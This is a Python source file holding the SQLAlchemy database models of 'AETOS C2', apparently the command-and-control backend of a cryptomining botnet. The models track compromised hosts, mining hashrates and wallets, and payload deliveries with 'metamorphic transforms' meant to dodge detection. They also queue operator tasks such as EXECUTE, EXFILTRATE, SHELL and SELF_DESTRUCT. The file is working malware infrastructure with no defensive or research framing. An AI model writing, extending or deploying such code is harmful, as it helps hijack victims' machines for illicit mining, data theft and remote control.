"""
AETOS C2 — Database Models
────────────────────────────
SQLAlchemy ORM models for agent management, task tracking,
payload versioning, and operator accounts.
"""

from datetime import datetime, timezone
from enum import Enum as PyEnum
from typing import Optional
import uuid

from sqlalchemy import (
    Column, String, Integer, BigInteger, Float, Boolean, DateTime,
    Text, LargeBinary, Enum, ForeignKey, Index, JSON
)
from sqlalchemy.ext.asyncio import create_async_engine, AsyncSession
from sqlalchemy.ext.asyncio import async_sessionmaker
from sqlalchemy.orm import DeclarativeBase, relationship
import config


# ─── Base ──────────────────────────────────────────────────────────────────────

class Base(DeclarativeBase):
    pass


# ─── Enums ─────────────────────────────────────────────────────────────────────

class AgentStatus(str, PyEnum):
    REGISTERED = "registered"       # Initial registration, not yet authenticated
    AUTHENTICATED = "authenticated" # Passed HMAC challenge-response
    ACTIVE = "active"              # Key exchange complete, receiving tasks
    MINING = "mining"              # Currently executing mining payload
    SLEEPING = "sleeping"          # In sleep mode
    DEAD = "dead"                  # Missed check-in window
    DESTROYED = "destroyed"        # Self-destruct command issued


class TaskStatus(str, PyEnum):
    PENDING = "pending"            # Waiting for agent to retrieve
    DELIVERED = "delivered"        # Sent to agent
    ACKNOWLEDGED = "acknowledged"  # Agent confirmed receipt
    COMPLETED = "completed"        # Agent reported completion
    FAILED = "failed"             # Agent reported failure
    EXPIRED = "expired"           # Agent never retrieved before timeout


class TaskType(str, PyEnum):
    START_MINING = "START_MINING"
    STOP_MINING = "STOP_MINING"
    UPDATE_MODULE = "UPDATE_MODULE"
    SELF_DESTRUCT = "SELF_DESTRUCT"
    SLEEP = "SLEEP"
    CHECKIN = "CHECKIN"
    EXECUTE = "EXECUTE"
    EXFILTRATE = "EXFILTRATE"
    SHELL = "SHELL"


# ─── Models ────────────────────────────────────────────────────────────────────

class Agent(Base):
    """Represents a compromised host running the AETOS agent."""
    __tablename__ = "agents"

    id = Column(String(64), primary_key=True)  # Hardware-fingerprinted agent ID
    campaign_id = Column(String(64), nullable=False, index=True)

    # System information
    hostname = Column(String(256), nullable=True)
    os_type = Column(String(32), default="linux")
    os_version = Column(String(128), nullable=True)
    architecture = Column(String(16), default="x86_64")
    cpu_model = Column(String(256), nullable=True)
    cpu_cores = Column(Integer, nullable=True)
    ram_mb = Column(BigInteger, nullable=True)
    username = Column(String(128), nullable=True)
    privileges = Column(String(32), nullable=True)  # "root" or "user"

    # Network information
    internal_ip = Column(String(64), nullable=True)
    external_ip = Column(String(64), nullable=True)
    mac_address = Column(String(32), nullable=True)

    # State
    status = Column(Enum(AgentStatus), default=AgentStatus.REGISTERED, index=True)
    last_seen = Column(DateTime(timezone=True), default=lambda: datetime.now(timezone.utc))
    first_seen = Column(DateTime(timezone=True), default=lambda: datetime.now(timezone.utc))
    check_in_count = Column(Integer, default=0)

    # Cryptographic state
    challenge_nonce = Column(String(128), nullable=True)  # Active challenge for auth
    session_key_hash = Column(String(128), nullable=True)  # Hash of active session key
    public_key_hex = Column(Text, nullable=True)           # Agent's ECDH public key

    # Mining state
    current_hashrate = Column(Float, nullable=True)
    total_hashes = Column(BigInteger, default=0)
    mining_pool = Column(String(256), nullable=True)

    # Relationships
    tasks = relationship("Task", back_populates="agent", cascade="all, delete-orphan")
    payloads = relationship("PayloadDelivery", back_populates="agent", cascade="all, delete-orphan")

    # Indexes for common queries
    __table_args__ = (
        Index("idx_agent_status_last_seen", "status", "last_seen"),
        Index("idx_agent_campaign", "campaign_id"),
    )

    def update_last_seen(self):
        self.last_seen = datetime.now(timezone.utc)
        self.check_in_count += 1


class Task(Base):
    """A command/task issued to an agent by the operator."""
    __tablename__ = "tasks"

    id = Column(String(36), primary_key=True, default=lambda: str(uuid.uuid4()))
    agent_id = Column(String(64), ForeignKey("agents.id"), nullable=False, index=True)
    
    task_type = Column(Enum(TaskType), nullable=False)
    status = Column(Enum(TaskStatus), default=TaskStatus.PENDING, index=True)
    
    # Task parameters (JSON)
    parameters = Column(JSON, nullable=True)
    
    # Results
    result = Column(Text, nullable=True)
    error = Column(Text, nullable=True)
    
    # Timestamps
    created_at = Column(DateTime(timezone=True), default=lambda: datetime.now(timezone.utc))
    delivered_at = Column(DateTime(timezone=True), nullable=True)
    completed_at = Column(DateTime(timezone=True), nullable=True)
    expires_at = Column(DateTime(timezone=True), nullable=True)
    
    # Who issued the task
    issued_by = Column(String(64), default="operator")

    # Relationship
    agent = relationship("Agent", back_populates="tasks")

    __table_args__ = (
        Index("idx_task_agent_status", "agent_id", "status"),
    )


class PayloadDelivery(Base):
    """Tracks payload deliveries to agents for auditability."""
    __tablename__ = "payload_deliveries"

    id = Column(String(36), primary_key=True, default=lambda: str(uuid.uuid4()))
    agent_id = Column(String(64), ForeignKey("agents.id"), nullable=False, index=True)
    
    # Payload metadata
    payload_hash = Column(String(128), nullable=False)  # SHA-256 of delivered binary
    payload_size = Column(BigInteger, nullable=False)
    payload_type = Column(String(64), nullable=True)     # e.g., "xmrig", "custom"
    
    # Transformation metadata
    transforms_applied = Column(JSON, nullable=True)  # List of metamorphic transforms used
    compilation_time_ms = Column(Integer, nullable=True)
    
    # Delivery metadata
    delivered_at = Column(DateTime(timezone=True), default=lambda: datetime.now(timezone.utc))
    encryption_key_hash = Column(String(128), nullable=True)  # Hash of session key used

    # Relationship
    agent = relationship("Agent", back_populates="payloads")


class Operator(Base):
    """Operator account for C2 dashboard access."""
    __tablename__ = "operators"

    id = Column(String(36), primary_key=True, default=lambda: str(uuid.uuid4()))
    username = Column(String(64), unique=True, nullable=False, index=True)
    password_hash = Column(String(256), nullable=False)
    
    # MFA
    totp_secret = Column(String(64), nullable=True)
    mfa_enabled = Column(Boolean, default=False)
    
    # State
    is_active = Column(Boolean, default=True)
    last_login = Column(DateTime(timezone=True), nullable=True)
    created_at = Column(DateTime(timezone=True), default=lambda: datetime.now(timezone.utc))
    
    # Permissions
    role = Column(String(32), default="operator")  # "admin" or "operator"


class CampaignConfig(Base):
    """Per-campaign configuration storage."""
    __tablename__ = "campaign_configs"

    id = Column(String(64), primary_key=True)  # Campaign ID
    name = Column(String(128), nullable=False)
    description = Column(Text, nullable=True)
    
    # Mining configuration
    mining_pool = Column(String(256), nullable=True)
    mining_wallet = Column(String(256), nullable=True)
    mining_algo = Column(String(32), nullable=True)
    max_cpu_usage = Column(Integer, default=50)
    
    # Operational parameters
    check_in_interval = Column(Integer, default=300)  # seconds
    dead_man_timeout = Column(Integer, default=3600)  # seconds
    
    # State
    is_active = Column(Boolean, default=True)
    created_at = Column(DateTime(timezone=True), default=lambda: datetime.now(timezone.utc))
    agent_count = Column(Integer, default=0)


# ─── Database Engine Setup ──────────────────────────────────────────────────────

def get_engine(use_sqlite: bool = False):
    """Create the async database engine."""
    url = config.DATABASE_URL_SQLITE if use_sqlite else config.DATABASE_URL
    return create_async_engine(
        url,
        echo=False,
        pool_size=20,
        max_overflow=10,
        pool_pre_ping=True,
    )


def get_session_factory(engine):
    """Create an async session factory."""
    return async_sessionmaker(
        engine,
        class_=AsyncSession,
        expire_on_commit=False,
    )


async def init_database(engine):
    """Create all tables."""
    async with engine.begin() as conn:
        await conn.run_sync(Base.metadata.create_all)
